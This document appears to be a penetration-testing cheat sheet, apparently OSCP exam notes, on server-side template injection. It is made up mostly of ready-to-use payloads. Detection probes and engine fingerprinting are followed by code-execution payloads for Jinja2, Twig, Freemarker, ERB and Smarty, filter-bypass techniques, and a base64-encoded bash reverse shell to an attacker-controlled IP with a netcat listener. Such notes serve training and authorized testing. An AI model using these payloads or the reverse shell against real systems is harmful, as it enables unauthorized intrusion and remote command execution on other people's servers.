# SSTI (Server-Side Template Injection) — Methodology

> User input gets embedded into a server-side template that is then **rendered**. The engine evaluates your input as template code. When the engine is backed by a full language (Jinja2→Python, Twig→PHP, Freemarker/Velocity→Java, ERB→Ruby), template evaluation → object traversal → **code execution**.


---


## Detection — the polyglot + math probe
Fire this polyglot first; it breaks or triggers something in most engines:
```
${{<%[%'"}}%\
```
Then the math probe in each syntax (7*7 only becomes 49 if evaluated):
```
{{7*7}}      → 49   : Jinja2, Twig, Nunjucks   ( {{ }} engines )
${7*7}       → 49   : Freemarker, some Java/EL
<%= 7*7 %>   → 49   : ERB (Ruby)
#{7*7}       → 49   : Ruby / Slim / some others
*{7*7}       → 49   : Thymeleaf
{7*7}        → 49   : Smarty (PHP)
```

## Fingerprint — narrow `{{ }}` to the exact engine
The key discriminator once `{{7*7}}` → `49`:
```
{{7*'7'}}
   → 7777777   = Jinja2  (Python string repetition)
   → 49        = Twig    (PHP numeric coercion)
```
That one test separates the two most common OSCP engines. If `{{7*7}}` does nothing, work down the syntax table above.

---

## Exploit → RCE, per engine

### Jinja2 / Flask (Python)  — most common on OSCP
RCE = walk from any object's `__globals__` to the `os` module. Try in order (apps filter different globals):
```
{{ lipsum.__globals__.os.popen('id').read() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
```
Fallback when the above are filtered — enumerate subclasses and find `subprocess.Popen` / `os._wrap_close`:
```
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

### Twig (PHP)
Version-dependent; try:
```
{{ ['id'] | filter('system') }}
{{ ['id',''] | sort('system') }}
{{ _self.env.registerUndefinedFilterCallback('system') }}{{ _self.env.getFilter('id') }}
```

### Freemarker (Java)
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
```

### ERB (Ruby)
```
<%= system('id') %>
<%= IO.popen('id').read %>
```

### Smarty (PHP)
```
{system('id')}
{php}system('id');{/php}
```

### Velocity (Java) — brief
Chain `.getClass().forName("java.lang.Runtime")...exec("id")`; look up the full gadget when you confirm Velocity.

---

## Reverse shell — dodge the quote-hell
Nested bash inside a template inside a URL breaks on quotes. **Base64 the bash payload:**
```
# encode on Kali:
echo -n 'bash -i >& /dev/tcp/<KALI_IP>/443 0>&1' | base64

# Jinja2:
{{ lipsum.__globals__.os.popen('echo <BASE64> | base64 -d | bash').read() }}
```
Listener up first: `nc -lnvp 443`

## 6. Filter bypass (if keywords/`__globals__` are blocked)
- Attribute access via brackets: `['__globals__']` instead of `.__globals__`
- `|attr('__globals__')` filter
- Use `request` object: `request['application']['__globals__']...`
- String concat / hex / unicode to rebuild blocked words: `request|attr('__cl'+'ass__')`

---

## Mechanism to remember (so you can rebuild any payload)
Every SSTI→RCE is the same shape: **the engine evaluates a real language → from a reachable built-in object, traverse to the module that runs OS commands.** Jinja2: object → `__globals__` → `os.popen`. Twig: filter callback → `system`. Freemarker: `Execute` utility. You're not memorising strings; you're walking an object graph to `exec`. Understand the walk and a broken copy-paste payload is a two-minute fix, not a wall.

## References
- PortSwigger SSTI: https://portswigger.net/web-security/server-side-template-injection
- PayloadsAllTheThings SSTI: https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection
